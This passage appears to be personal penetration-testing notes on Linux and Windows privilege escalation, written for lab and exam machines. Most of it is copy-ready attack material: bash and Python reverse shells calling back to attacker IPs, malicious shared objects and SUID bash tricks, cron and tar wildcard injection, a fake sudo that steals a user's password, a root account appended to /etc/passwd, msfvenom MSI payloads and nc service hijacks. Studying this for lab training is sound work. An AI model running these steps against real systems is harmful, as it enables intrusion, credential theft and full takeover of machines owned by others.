cd /tmp
echo "/bin/bash" >> cp
chmod +x cp
export PATH=/tmp:$PATH
./backup
```

we get root shell
```
root@ubuntu:#
```

alternatively , you could have also added a reverse shell on another port
now , create our own `cp` binary in the `/tmp` with a reverse shell in it 
```
echo "sh -i >& /dev/tcp/<kali ip>/4444 0>&1" > /tmp/cp
```
start listener in another terminal :
```
rlwrap -cAr nc -lvnp 4444
```

##### ==🟢SUID shared object (.so) injection : ==

find a `-so` executables
then run this to check the files its asking for but not available 
```
strace /usr/local/bin/suid-so 2>&1 | grep -iE "open|access|no such file"
# replace the file name with the shared file name/location
```
ex we get its asking for another shared object : `/home/user/.config/libcalc.so`
create that directory by `mkdir /home/user/.config`
go inside that directory and create a exploit : 
```
nano exploit.c
```
and paste this code 
```
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor));

void inject() {
        setuid(0);
        system("/bin/bash -p");
}
```
give permission `chmod +x exploit.c`
compile the code to that location it asks for 
```
gcc -shared -fPIC -o /home/user/.config/libcalc.so exploit.c
```
now again run the initial executable
```
/usr/local/bin/suid-so
# run directly , you will get a root shell now
```
##### ==🟢Environment Variables (without absolute service path) : ==

find if you have any env files : `/usr/local/bin/suid-env`
Find what it executes : `strings /usr/local/bin/suid-env`

see if it starts any service without providing the full path

if no , create an exploit : 
```
nano service.c
```
and paste the code :
```
int main() {
        setuid(0);
        system("/bin/bash -p");
}
```
Compile it:
```
gcc -o service service.c
```
Put your directory first in PATH
```
PATH=.:$PATH
# "." means: the current directory
```
now just run the executable again : 
```
/usr/local/bin/suid-env
```

Environment Variables (without absolute service path) : will work only for bash version less than 4.0

### ==🔵Cron tabs :==

Go to `crontab.guru` website and enter cron tab to see what it means
`*/2` - at every 2nd minute
`minute ; hour ; day of month ; month ; day of week`
ex. `* * * * * kali /bin/bash /home/kali/Downloads/code/code.sh`
add user name and shell also

everything after # ends is a cron

```
cat /etc/crontab
```
if it has a script `cat` it also : 
```
cat /usr/local/bin/backup.sh
```
###### ==🔵Weak File Permissions : ==

1. View System-wide crontab : cat /etc/crontab
2. see which user is executing it
3. check if path is writeable : la -la "full path to script"
4. locate `<filename>`

==🔵replace content of file with : ==

==🔴If the file is un-writeable , remove the file (rm) and then place a new file in its place (nano)==

```
echo "sh -i >& /dev/tcp/<kali ip>/4444 0>&1" >> /opt/helloworld.sh
# sh -i >& /dev/tcp/<kali ip>/4444 0>&1
# bash -i >& /dev/tcp/<kali ip>/4444 0>&1
```
`>>` - to append
`>` - to replace

IMPORTANT : This script should be in starting "#!/bin/bash"
```
#!/bin/bash
<put bash reverse shell>
```
and start listener on kali
```
rlwrap -cAr nc -lvnp 4444
```

###### ==🔵.so (shared object) : ==

```
cat /etc/crontab
```
if you get like : 
```
  *  *  *  *  * root       /usr/bin/log-sweeper
```

search for strings it has : 
```
strings /usr/bin/log-sweeper
```
check if it contains any shared object like 
```
utils.so
```

According to the strings output, it looks like the binary uses a utils.so file. We can search the filesystem for it and see if it exists.
```
find / -name utils.so 2>/dev/null
```
it gives output : 
```
/usr/local/lib/utils/utils.so
```

This file exists in `/usr/local/lib/utils/utils.so`. According to `/etc/crontab`, the `/usr/local/lib/utils/` folder is the last folder that it searches for `.so` files in the hierarchy. If we are allowed to write to any of the directories that come before it, we might be able to use this to escalate privileges.
because the `cat /etc/crontab` has : 
```
LD_LIBRARY_PATH=/usr/lib:/usr/lib64:/usr/local/lib/dev:/usr/local/lib/utils
```

make a test file
```
echo 'hello' > test.txt
```
now well try to put it in the path of the `LD_LIBRARY_PATH` one by one and see where it works : 
```
[pablo@sybaris tmp]$ cp test.txt /usr/lib
cp test.txt /usr/lib
cp: cannot create regular file ‘/usr/lib/test.txt’: Permission denied

[pablo@sybaris tmp]$ cp test.txt /usr/lib64
cp test.txt /usr/lib64
cp: cannot create regular file ‘/usr/lib64/test.txt’: Permission denied

[pablo@sybaris tmp]$ cp test.txt /usr/local/lib/dev
cp test.txt /usr/local/lib/dev
```

We are allowed to write into `/usr/local/lib/dev/`. Since crontab will search this directory before `/usr/local/lib/utils/`, we can write a malicious `utils.so` file to `/usr/local/lib/dev/`, and the cronjob will use that instead.

To exploit this, we first create a C script that will set the SUID bit of /bin/bash.

```
nano exploit.c
```

```
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor)); 

void inject() {
        system("chmod +s /bin/bash");
}
```

Now, we transfer the file over to the remote host.
```
wget 192.168.45.192/exploit.c
```

Then we compile the file like so:
```
gcc -fPIC -shared exploit.c -o utils.so
```

Now move the utils.so file over to `/usr/local/lib/dev`.
```
cp utils.so /usr/local/lib/dev/
```
Once we have done this, we are done with our exploit. All we have to do is to wait for the cronjob to execute. After a few minutes, we check to see if the SUID bit of /bin/bash has been set.

```
ls -la /bin/bash
```

```
[pablo@sybaris tmp]$ ls -la /bin/bash
ls -la /bin/bash
-rwsr-sr-x. 1 root root 964536 Mar 31  2020 /bin/bash
```

From here, we can easily get a root shell by running:
```
/bin/bash -p
```

###### ==🔵PATH Manipulation : ==
View the contents of the system-wide crontab:  
```
cat /etc/crontab
```
Note that the PATH variable starts with **/home/user** which is our user's home directory.
Create a file called **overwrite.sh** in your home directory with the following contents:
```
#!/bin/bash  
cp /bin/bash /tmp/rootbash  
chmod +xs /tmp/rootbash
```
Make sure that the file is executable:
```
chmod +x /home/user/overwrite.sh
```
Wait for the cron job to run (should not take longer than a minute). Run the /tmp/rootbash command with -p to gain a shell running with root privileges:
```
/tmp/rootbash -p
```
or 
change the path ! 
```
export PATH=/tmp:$PATH
# export PATH=<directory which you want to add to path>:$PATH
# echo $PATH
```
###### ==🔵Tar wildcard injection `(.tar.gz *)` or `(tar *)`:==

cat the cron job file 
if it has `tar czf /tmp/backup.tar.gz *`
check gtfo bin if it has `-- option name` available or not
then in the path it takes , create these files : 
Create a script that will run as root:
```
cat > shell.sh <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chmod 4755 /tmp/rootbash
EOF
```
Make it executable:
```
chmod +x shell.sh
```
Now create the malicious filenames:
```
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'
```
Check them:
```
ls -la
```
After it cron executes (ex. after every minute) , check:
```
ls -l /tmp/rootbash
```
Then:
```
/tmp/rootbash -p
```


Enumerate cron jobs
```
cat /etc/crontab
```
The interesting entry:
```
*/3 * * * * root /usr/local/bin/backup.sh
```
A script executes every three minutes with root privileges.
Inspect it:
```
cat /usr/local/bin/backup.sh
```
The important operation is:
```
tar -cf /opt/backups/website.tar *
```
The script executes from:
```
/var/www/html
```
The directory is writable by our current user.

Understand tar wildcard injection
When the shell expands `*`, filenames beginning with `--` are passed to `tar` as command-line options.
GNU tar supports:
- `--checkpoint=1`: Generate a checkpoint after every record.
- `--checkpoint-action=exec=...`: Execute a command at each checkpoint.
We can abuse these options to execute a script as root.

Create the privilege escalation script
Navigate to the writable directory:
```
cd /var/www/html
```
Create the script:
```
echo '#!/bin/bash' > exploit.sh
echo 'chmod u+s /bin/bash' >> exploit.sh
chmod +x exploit.sh
```
This script adds the SUID bit to `/bin/bash`.

Create malicious filenames
```
touch -- "--checkpoint=1"
```
then : 
```
touch -- "--checkpoint-action=exec=bash exploit.sh"
```
When the root cron job executes `tar`, these filenames are interpreted as options.
The `exploit.sh` script gets executed with root privileges.

Verify SUID
Wait for the cron job to execute.
Monitor the permissions:
```
ls -la /bin/bash
```
Expected:
```
-rwsr-sr-x 1 root root ... /bin/bash
```
The `s` indicates that the SUID bit is enabled.

Obtain root shell
Execute:
```
/bin/bash -p
```
Verify:
```
id
whoami
```

### ==🔵Process Snooping with pspy :==

The reason is that `/etc/crontab` is NOT the only place where scheduled tasks are configured.
pspy uses process monitoring, not cron-file inspection.

download pspy 64 bit from 
https://github.com/dominicbreuker/pspy
now transfer the pspy file to the victim machine
give permissions : 
```
chmod +x pspy64 
```
run : 
```
./pspy64 
```
==🔴UID=0 is for processes run by root==
- `UID=0` means root.
- `PID` identifies the process.
- The command tells you what is being executed.
Wait for 15 minutes max

Also for other UID , check what all users are in the `root` group by reading `/etc/passwd` because user UID can be of non-root but it can be in the `root` group

##### ==🔴Modifiable permissions on scripts running by root (UID=0)==

==🔵EXAMPLE 1 : ==

see for any script running as root `CMD: UID=0 PID=2687 | /bin/bash /opt/log-backup.sh `
and check you permissions on the script
```
ls -la /opt/log-backup.sh
```
put our reverse shell in the script : 
```
echo "sh -i >& /dev/tcp/192.168.45.197/4444 0>&1" >> /opt/log-backup.sh
```

Then on Kali, start a netcat listener.
```
nc -nvlp 4444
```
After waiting a bit, we get a connection back as root.

==🔵EXAMPLE 2 : ==

If you see execute so many time
```
CMD: UID=0  PID=7928 | python /usr/bin/asinfo -v STATUS
```

Check permissions
```
ls -al /usr/bin/asinfo
# ex. lrwxrwxrwx
```
Insert the reverse shell payload
```
echo "bash -i >& /dev/tcp/192.168.45.217/443 0>&1" > /usr/bin/asinfo
```
Start your listener on Kali
```
rlwrap -cAr nc -lvnp 443
```
Verify access after receiving the shell

##### ==🔴Absolute path not mentioned of binary==

ex. if uid=0 is running `sudo cat /etc/shadow ` again and again 
but we can do path hijacking since the sudo is not having a defined path 
create a new file in `/tmp` : 
```
cd /tmp
```
make sudo file of ours : 
```
nano sudo 
```
enter script : 
```
#!/bin/bash

read frank_pass
echo $frank_pass > /tmp/frank_pass
# it will print what user enters in /tmp folder 
# go and see by `ls -al /tmp` then cat that `cat /tmp/frank_pass`
```
give it permissions to execute
```
chmod +x sudo
```
we go to home and edit the `.bashrc` file 
```
nano .bashrc
```
in starting only after the comments , add line 
```
PATH=/tmp:$PATH
```
save and exit 
now to update the PATH we run : 
```
source .bashrc
```
now we wait till the user enetrs the password after running sudo and we get the password
now cat into the file in `/tmp` to see the file
now we will fix the sudo in the `~/.bashrc` file 
remove the `/tmp` entry we made in PATH line , keep rest PATH line as it is
save and exit
again save by source
```
source .bashrc
```
or use full path for sudo since path is updated now 
```
/usr/bin/sudo su
```

##### ==🔴if the file path is mentioned but what all libraries it uses in the files are modifiable==
if the file path is mentioned but what all libraries it uses in the files are modifiable : 
for ex. if root is running : `/opt/server_admin/reporter.py `
check if we can overwrite it : 
```
tmp$ ls -al /opt/server_admin/reporter.py 
-rwxr--r-- 1 root root 424 Jan 16  2019 /opt/server_admin/reporter.py
```
it is using absolute path so we cant change it 
now see the contents of the file :
```
cat /opt/server_admin/reporter.py
```
if it is using 
```
import os
#os.system(command)
```
it is using `import os` and then a system command 
so well change the contents of that `os` library itself
The paths that come configured out of the box on Ubuntu 16.04, in order of priority, are:
```
- Directory of the script being executed
- /usr/lib/python2.7
- /usr/lib/python2.7/plat-x86_64-linux-gnu
- /usr/lib/python2.7/lib-tk
- /usr/lib/python2.7/lib-old
- /usr/lib/python2.7/lib-dynload
- /usr/local/lib/python2.7/dist-packages
- /usr/lib/python2.7/dist-packages
```
For other distributions, run the command below to get an ordered list of directories:
```
python -c 'import sys; print "\n".join(sys.path)'
```
so we see 1 by 1 all the folder where that library is present
for ex. we found it in 
```
/usr/lib/python2.7$ ls -al
-rwxrwxrwx  1 root   root    25910 Jan 15  2019 os.py
```
we found `os.py` file here
which was being used in the python file as `import os`
we have write permission also on this 
now we edit the python file 
```
/usr/lib/python2.7$ nano os.py
```
in the last of the file , add a reverse shell of python 
we dont need to import os since we are already in os 
remove semicolons also `;` and `import os` and `os.<filename>`
so our revesere shell will become 
```
import socket,subprocess
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("10.10.14.138",4444))
dup2(s.fileno(),0)
dup2(s.fileno(),1)
dup2(s.fileno(),2)
import pty
pty.spawn("sh")
```
start a reverse listener on kali 
```
┌──(kali㉿kali)-[~/Downloads]
└─$ rlwrap -cAr nc -lvnp 4444
```
paste it in last of `os.py` file and save and exit
now we wait to get root shell on our kali 

### ==🔵Internal service running : ==

```
ss -ntlpu
OR
ss -ntlu
```

The `ss -ntlpu` command reveals a service listening on `127.0.0.1:8000` that was not visible in external port scans. To access this internal service, ligolo-ng creates a network tunnel from the compromised machine to the attacker's Kali system.

Then after setting up ligolo , from our kali run : 
```
sudo nmap 240.0.0.1 -sV -p8000
```

### ==🔵Linux Capabilities : ==
```
getcap -r / 2>/dev/null
```
see which all has SUID bit set ex. `cap_setuid+ep`
go to gtfo bins now to see
if `:py` doesn't work , use `:python3`

also see if it has `cap_dac_read_search+ep` capability set 
for ex. if `./vim` has it 
you run command `./vim /etc/shadow` to read any file

for ex. if `/usr/bin/python3.10 cap_setuid=ep` has it set :
```
/usr/bin/python3.10 -c "import os; os.setuid(0); os.system('/bin/bash')"
```

ex. for `vim` :
```
./vim -c ':python3 import os; os.setuid(0); os.execl("/bin/sh", "sh", "-c", "reset; exec sh")'
```

for `view` :
```
./view -c ':python3 import os; os.setuid(0); os.execl("/bin/sh", "sh", "-c", "reset; exec sh")'
```

`CAP_SETUID` allows a process to change its user ID.
Normally, an ordinary user cannot simply change their UID to root.
However, this machine has incorrectly assigned `CAP_SETUID` to the Python interpreter.
Because of this, Python can change its process UID to `0`.

### ==🔵ssh keys : ==

```
cd /home/<username>/.ssh

/root/.ssh
```

if you get it :
```
chmod 600 id_rsa
```

```
ssh -i id_rsa <username>@<IP>
```
try for all the usernames on the machine , including root also

---------

IF YOU GET THESE 3 FILES : 
- `id_rsa` or another private key file — potentially lets us authenticate as `max`.
- `authorized_keys` — tells SSH which public keys are allowed to authenticate as `max`.
- `scp_wrapper.sh` — a custom script that controls or restricts SCP operations.

We make a modified copy:
```
cp extracted/max/.ssh/authorized_keys .
gedit authorized_keys
```
Suppose the original entry is :
```
command="/home/max/scp_wrapper.sh",no-port-forwarding ssh-rsa AAAAB3...
```
The modified entry should retain the actual public key but remove the restrictions:
```
ssh-rsa AAAAB3...
```
The public key itself is unchanged. We're removing the options that force the SSH session to execute the wrapper instead of allowing a normal shell.

First, try the normal command:
```
scp -i id_rsa authorized_keys max@$IP:/home/max/.ssh/authorized_keys
```
Modern OpenSSH versions use SFTP as the default transport for SCP.
However, the target's custom wrapper is designed around the older SCP protocol. The SFTP request doesn't follow the protocol the wrapper expects.

Therefore, use:
ONLY CHANGE THE `IP` AND `USERNAME` HERE
LET THE FULL PATH IN LAST BE SAME
```
scp -O -i id_rsa authorized_keys max@192.168.143.100:/home/max/.ssh/authorized_keys
```
The `-O` option means:
```
-O = Use the legacy SCP protocol instead of SFTP.
```
This makes the transfer compatible with the target's SCP wrapper.
The modified `authorized_keys` file is now uploaded to the target.

Now try:
```
ssh -i id_rsa max@$IP
```
The authentication process reads the updated `authorized_keys` file.

### ==🔵Linux 'Docker' Group Abuse==

The command `id` shows we are a member of the docker group.
```
#if you run : 
id

#and in last you get : 
999(docker)
```

First check what images we have available to us:
```
docker image ls
```

now run 
replace the `<image name>` with what the previous command gives you ex .`redmine`
```
/usr/bin/docker run -v /:/mnt --rm -it <IMAGE NAME> chroot /mnt bash
```


### ==🔵Linux `Disk` Group Abuse==

Enumerate your group memberships:
```
id
```
Expected output includes:
```
groups=...,6(disk)
```
`<username>` belongs to the disk group.

This can allow a user to access the underlying filesystem and read sensitive files

Identify the root filesystem
Run :
```
df -h
```
In `Mounted on` column , look for `/`
Look for the root filesystem (`/`).
Example:
```
/dev/mapper/ubuntu--vg-ubuntu--lv
```

Access the filesystem using debugfs
Run:
```
debugfs /dev/mapper/ubuntu--vg-ubuntu--lv
```
You should get an interactive prompt:
```
debugfs:
```
`debugfs` is a filesystem debugging utility that can inspect an ext filesystem directly through its block device.
Since `<username>` belongs to the disk group, she can use this access to bypass normal filesystem permissions.

-----

NOW FROM HERE , AFTER GAINING ACCESS : 

==🔴read root private ssh key and use it to login : ==
```
cat /root/.ssh/id_rsa
```

We copy the id_rsa key and change the permissions using chmod 600 id_rsa,and log right into the root account using the id_rsa

paste the key : 
```
nano id_rsa
```
give permissions : 
```
chmod 600 id_rsa
```

connect : 
```
ssh root@192.168.180.181 -i id_rsa
```


==🔴Read `/etc/shadow`==
Inside the debugfs prompt:
```
cat /etc/shadow
```
You should see the contents of the shadow file.
Find the entry beginning with:
```
root:$6$
```
The `$6$` prefix identifies a SHA-512 crypt password hash.
Crack the Root Password

Exit:
```
quit
```



### ==🔵Kernel Exploits : ==

get the kernel version of machine first
```
uname -a
```
then search on google for ex. `Linux debian 2.6.32-5-amd64 exploit`
or go to exploit db and serach for `linux kernel <version number>`
```
searchsploit -m <exploit full name/path>
```
use only verified exploits and prefer `.c` exploits , not `c++`
now download it to kali and start a python server and transfer the exploit to victim machine
now compile the `.c` code , see the exploit code for the compiling code
==🔴COMPILE ON THE TARGET MACHINE ==
```
# gcc exploit.c –o exploit
# g++ exploit.c –o exploit
```
then run : 
```
./<new compiled filename>
```

###### ==🔴CVE: CVE-2010-3904 | Name: rds ==

http://www.exploit-db.com/exploits/15285

download and transfer to victim linux first 

then on victim linux : 
```
gcc 15285.c -o exploit
chmod +x exploit
/exploit
```



### ==🔵Browsing common file locations with credentials : ==

----

find /var/www -name ".htusers.php" 2>/dev/null

---

If you got a shell through wordpress : 

Browsing `/var/www/html` shows a db.php file
Reading the contents of this provides us with login information for MySQL.

### ==🔵Password reuse :==

- `/etc/passwd`, which reveals a user named `patrick`.
- Test weak/default credentials for `patrick` (password matches the username: `patrick : patrick`).
```
su patrick 
# the password is the same as username
```
- Log in or switch to `patrick` (via SSH or the shell) to grab the local user flag (`local.txt`).

---

if you get any database password ; check `su root` if password reuse is there


### ==🔵password files readable/writeable : ==

check if `/etc/passwd` is writeable :
```
ls -la /etc/passwd
```

Generate password on attacking machine:
```
openssl passwd -1 -salt password password 
```
Echo the password and new user to the end of /etc/passwd on the target machine.

```
echo 'owned:$1$password$Da2mWXlxe6J7jtww12SNG/:0:0:owned:/root:/bin/bash' >> /etc/passwd
```

`su` to new user:
```
su owned
password : password 
```

------

```
ls -la /etc/passwd
ls -la /etc/shadow

# create a new passowrd hash and paste it there : 
openssl passwd -6 password123 #create a new passowrd hash ; $6$ is sha512
```
OR 
crack the hash using john if the file is readable and the password hash is visible


### ==🔵read bash (commands and password entered) history : ==
```
cat ~/.*history
# .zsh_history ; python history ; mysql history
```


### ==🔵Network File System (NFS) : ==
Check the NFS share configuration on the victim machine :
```
cat /etc/exports
```
if it has entry like `/tmp *(rw,sync,insecure,no_root_squash,no_subtree_check)`
which confirms : 
we can see that `/tmp` was exported with `no_root_squash` enabled and `rw` which is read , write the `sync` option shows whatever we will write will be synced on the server immediately as well
and the wildcard `*` tells any hostname can mount this folder
i.e any machine on this network can mount this machine 
alternatively we can use nmap also
```
nmap --script=nfs-showmount <victim ip>
```
it shows victim is exporting `/tmp` folder 
and the wildcard `*` shows anyone on network can mount
now use sudo user always on kali 
we make a new temporary folder in which we will mount 
```
mkdir /tmp/nfs
```
now well mount it 
```
sudo mount -t nfs <victim ip>
# sudo mount -o rw,vers=3 -t nfs <victim ip>:<which folder is mountable> /tmp/nfs
```
now we go to the location we mounted 
```
cd /tmp/nfs
ls -al
```
we are now able to see the server files here
we copy the own bash of the target mahcine into the its own nfs folder first 
```
<victim machine command in the nfs folder>:/tmp$ cp /bin/bash .
```
then we copy it to our `/tmp` on our own kali for a copy
```
┌──(root㉿kali)-[/tmp]
└─# cp /tmp/nfs/bash .
```
then we remove it from the nfs as root from kali
```
┌──(root㉿kali)-[/tmp/nfs]
└─# rm -rf bash
```
then we cd into the nfs as root and copy the version of bash into the nfs 
```
┌──(root㉿kali)-[/tmp]
└─# cd nfs            
┌──(root㉿kali)-[/tmp/nfs]
└─# cp /tmp/bash . 
```
we give it suid and execute permission 
```
┌──(root㉿kali)-[/tmp/nfs]
└─# chmod +xs bash 
```
now we execute it on the victim go get root shell
```
user@debian:/tmp$ ./bash -p
```

### ==🔵Service Exploits (MySQL) : ==
Identifying the vulnerability : 
check if mysql is running as root : 
```
ps aux | grep mysql | grep root
```
check if you can login without password : 
```
mysql –u root
```
go to exploit db to get exploit and search for `mysql udf`
https://www.exploit-db.com/exploits/1518
download the exploit 
transfer the code form kali to victim machine 
follow the commands mentioned on how to compile 
```
 * $ gcc -g -c raptor_udf2.c
 * $ gcc -g -shared -Wl,-soname,raptor_udf2.so -o raptor_udf2.so raptor_udf2.o -lc
```
Connect to the MySQL service as the root user with a blank password:
```
mysql -u root
```
execute these commands one by one after logging into mysql : 
```sql
use mysql;
create table foo(line blob);
insert into foo values(load_file('/home/user/tools/mysql-udf/raptor_udf2.so'));
select * from foo into dumpfile '/usr/lib/mysql/plugin/raptor_udf2.so';
create function do_system returns integer soname 'raptor_udf2.so';
select do_system('cp /bin/bash /tmp/rootbash; chmod +xs /tmp/rootbash');
```
Exit out of the MySQL shell (type **exit** or **\q** and press **Enter**)
run to gain a shell running with root privileges:
```
/tmp/rootbash -p
```



### ==🔵browser saved passwords : ==
```
git clone https://github.com/alessandroz/lazagne
```

### ==🔵.pgp , .asc : ==

there will be 2 files present :
```
credential.pgp  tryhackme.asc
```
or some file will have a private key stored in it `cat <suspicious file>`

transfer both the files back to kali first

now on kali :
now put the hash in john 
```
gpg2john tryhackme.asc > hash.txt
```
now crack the hash
```
john hash.txt -wordlist=/usr/share/wordlists/rockyou.txt
```
we get cracked password

now, on the victim linux machine, import the pgp private key
```
gpg --import tryhackme.asc
```

decrypt the message with the passphrase (the password we got from cracking the hash)
```
gpg -d credential.pgp
```

we get the decrypted message
```
merlin:asuyusdoiuqoilkda312j31k2j123j1g23g12k3g12kj3gk12jg3k12j3kj123j
```
these are the credentials for the user merlin (username:password)
change the user now
```
su merlin
```
enter password
now from starting again try all privelege escalation vector since this is a new user


# ==🟣Windows Privilege Escalation==

If you get a restricted shell , type : 
```
whoami.exe /priv
```

To escalate to nt authority\system in same shell only and not need a rever shell :
```
.\PrintSpoofer64.exe -i -c cmd
```

World writeable :
```
C:\Windows\Temp
C:\Windows\Tasks
```

If you get error when replacing the binary :
```
The process cannot access the file because it is being used by another process.
```
Then move the original binary to some other location first or just rename it in the same folder : 
```
move C:\bd\bd.exe C:\bd\bd_backup.exe (orignal -> new path)
```
then move our reverse shell to the original path :
```
move reverse.exe C:\bd\bd.exe
```

check the current state and if we start start/stop service or it's autostart
```
sc.exe qc <binary name>
sc.exe query <binary name>
```

If you already shave a user shell and administrator password : 
use `runas` command
```
runas /user:Administrator "C:\Users\viewer\nc.exe -e cmd.exe 192.168.45.193 8080"
```
It will prompt for `Administrator` password

#### ==🔴Methodology : ==

- [ ] First run
```
whoami /all
```
if you are in administrators group but have medium integrity level , do UAC bypass
- [ ] then PowerUp, then PrivEscCheck, then WinPEAS.
- [ ] Check AlwaysInstallElevated
Enumerate : 
```
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer

reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer
```
For BOTH Registry keys :  `AlwaysInstallElevated` must be set to `1` (`0x1`) 
- [ ] Check in `C:\` folder for non default folders ; if you have any not original file like `windows.old` and if it has sam and system which you can download and dump
- [ ] `tree /F /A .` on C:/Users/ directory, look for suspicious files.
- [ ] Quick check Program Files to find non default Software
- [ ] Find stored credentials of putty
In powershell , run : 
```
reg query HKCU\Software\SimonTatham\PuTTY\Sessions /t REG_SZ /s
```
Other Windows Components > putty
- [ ] check powershell history
- [ ] Service Abuse
- [ ] Registry Attacks > Weak Registry Permissions
- [ ] Scheduled Tasks
#### ==🔵General : ==

Find Flag 
do manually first : `users > desktop/documents`
```
where /r C:\ local.txt
where /r C:\ proof.txt
```

==🔵if we didn't wanted a call back to our listener using a reverse shell==
==🔵we could have gotten system in same shell as well==
```
PrintSpoofer64.exe -c "C:\Windows\System32\cmd.exe" -i
# instead of reverse.exe we replaces it with cmd location
```

==🔵To check for our permissions on a file : ==
switch to PowerShell : 
```
powershell
```
run : 
```
Get-Acl -Path HKLM:\SYSTEM\CurrentControlSet\services\regsvc | fl
```
check for `Access : NT AUTHORITY\INTERACTIVE Allow  FullControl`
check for `Everyone`
we only look for  W (Write-only access)* , M (Modify access), F (Full access) for our group
so it means we can edit this path 
or 
```
icacls .
# "." here is current folder , for a location enter folder location
```

==🔵Admin to System privilege escalation :==
To get a local service shell if you are an admin 
```
C:\PrivEsc\PSExec64.exe -i -u "nt authority\local service" C:\PrivEsc\reverse.exe
```
get `PSExec64.exe` and a reverse shell in same folder
from here check `whoami /priv` or try other methods and escalate to system
Check "Windows UAC Bypass" for Admin Medium to High Integrity privilege escalation

==🔵If in powershell you are unable to execute scripts : ==
```
powershell -executionpolicy bypass
```

##### ==🔵Basic Manual enumeration : ==
###### User 
to check current user 
```
whoami
```
you need to get till "NT AUTHORITY\SYSTEM" or "Administrator"
to see what all users are present on system 
```
net user
```
to check which group the user belongs to 
```
net user <username>
```
###### Group : 
to see which all groups i am added to and Mandatory Label: 
```
whoami /groups
```
to see what all groups are made 
```
net localgroup
```
to see which all users are present in a particular group : 
```
net localgroup <group name>
```
to see what all users are in the administrators group : 
```
net localgroup administrators
```
###### OS : 
details about system (ex. kernel version , OS name , Hotfix) : 
```
systeminfo
```
Windows hotfixes and security updates installed on the machine : 
```
wmic qfe get *
```
###### Processes : 
so see what all processes are running
```
tasklist
tasklist /v               # for verbose
tasklist /svc             # processes mapped to services
```
###### Network : 
for  IP Address , Gateway :
```
ipconfig /all
```
routing table : 
```
route print
```
to see internally which all ports are open which were not visible from outside : 
```
netstat -ano
```
Firewall settings for the currently active network profile : 
```
netsh advfirewall show currentprofile
```
all Windows Firewall rules configured on the computer :
to check if port forwarding or reverse shells are not working 
```
netsh advfirewall firewall show rule name=all
```
###### Scheduled Tasks : 
```
schtasks /query /fo list /v
or
powershell Get-ScheduledTask
```

to see what all applications are installed : 
```
wmic product get *
wmic product get Caption, Description, InstallLocation, Name
```

Which all files do I have Read/Write permission to :
```
accesschk.exe -accepteula -uws "Users" "C:\Program Files" 2>nul
# for "users" group
```

to check all installed services : 
```
sc query
```

to check which all binaries have auto elevate privileges enabled :
```
reg query HKEY_CURRENT_USER\Software\Policies\Microsoft\Windows\Installer
reg query HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\Installer
```

to set integrity level of a file : 
```
icacls <file name> /setintegritylevel m
# m = medium 
# h = high
# you cannot set integrity level higher than that of your user
```
#### ==🔵Run Powerup.ps1 first then PrivescCheck :==

Run `PowerUp.ps1` to look for privilege escalation vectors
```
https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1
```
Start server on kali : 
```
python3 -m http.server 8000
```
Windows get file : 
```
certutil -f -urlcache http://192.168.49.124:8000/PowerUp.ps1 PowerUp.ps1
```
switch to PowerShell :
```
powershell
```

check current folder permissions first
```
icacls .
```
if no permissions , switch to some other folder

==🔵If in normal windows shell :==

**Load PowerUp into the current session**
```
. .\PowerUp.ps1
```
If error
```
Set-ExecutionPolicy -ExecutionPolicy Bypass -Scope Process -Force
. .\PowerUp.ps1
```

Verify that the function is loaded
```
Get-Command Invoke-AllChecks
```

Run all PowerUp checks
```
Invoke-AllChecks
```

==🔵If in evil-wrm :==
upload : 
```
upload PowerUp.ps1
```
run :
```
. .\PowerUp.ps1; Invoke-AllChecks
```

---

```
Check            : Modifiable Service Files
```

##### ==🔵Look for services which have==

Look for services which have
```
ModifiableFilePermissions : Write attributes
start name : local system
```

if you have 
```
seshutdown privilege
```
you can replace the service binary with something malicious and restart the machine

```
start type = demand start
service_start_name = local system
```

enumerate the details of the service : 
```
sc.exe qc <service name>
```
try to start
```
sc.exe start <service name> 
```
see if you have permissions or not

see if we can replace the service binary with our reverse shell 
```
copy .\reverseshell.exe C:<binary path>\keep original.exe name only in last
```

enumerate the service more 
```
sc.exe qc "service name"
```

```
START_TYPE = autostart
```
that means the service will auto start on startup , so we restart the machine
in powershell : 
```
restart-computer
```
remeber to keep listener running to get reverse shell


##### ==🔵AlwaysInstallElevated==

Enumerate : 
```
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer

reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer
```
For BOTH Registry keys : 
`AlwaysInstallElevated` must be set to `1` (`0x1`) 
`DisableMSI`  should be set  to `0` (`0x0`)  i.e False so we can execute our `.msi`

now well make a reverse shell of `.msi`
```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.163.199 LPORT=4444 -f msi > reverse.msi
```
enter our kali ip and port
start python server on kali : 
```
python3 -m http.server 8000
```
download on windows :
```
certutil -f -urlcache http://192.168.163.199:8000/reverse.msi reverse.msi
```
start listener on kali 
```
rlwrap -cAr nc -lvnp 4444
```
run the msi
```
.\reverse.msi
#if 1st one doesnt work , use : 
# msiexec /quiet /qn /i reverse.msi
```
well get a reverse shell back 

#### ==🔵PrivescCheck :==

Or see Windows privelege escalation > Service Abuse > Method 2 : Change the Service Executable path 

-----

Download from releases : 
```
https://github.com/itm4n/PrivescCheck/releases
```
Download : 
```
PrivescCheck.ps1
```

Start server on kali : 
```
python3 -m http.server 8000
```
Windows get file : 
```
certutil -f -urlcache http://192.168.49.124:8000/PrivescCheck.ps1 PrivescCheck.ps1
```
switch to PowerShell :
```
powershell
```


run : 
FROM CMD : (works)
```
powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck"
```

in powershell
```
iex;Invoke-PrivescCheck
```

Do ctrl+F
```
Severity: High
```
scroll above it , there will be the service name

run : 
```
(sc.exe sdshow <SERVICE NAME>|convertfrom-sddlstring).DiscretionaryAcl
OR 
sc.exe sdshow WSearch
```
see if it has 
```
Everyone: AccessAllowed
```

now transfer netcat to this location : `C:\windows\tasks\nc.exe`
then : 
```
sc.exe config <SERVICE NAME> binpath= "C:\windows\tasks\nc.exe -e powershell.exe 10.0.0.13 443"
```

on kali : 
```
nc -lvnp 443
```

Check again if the binary path name is modified or not
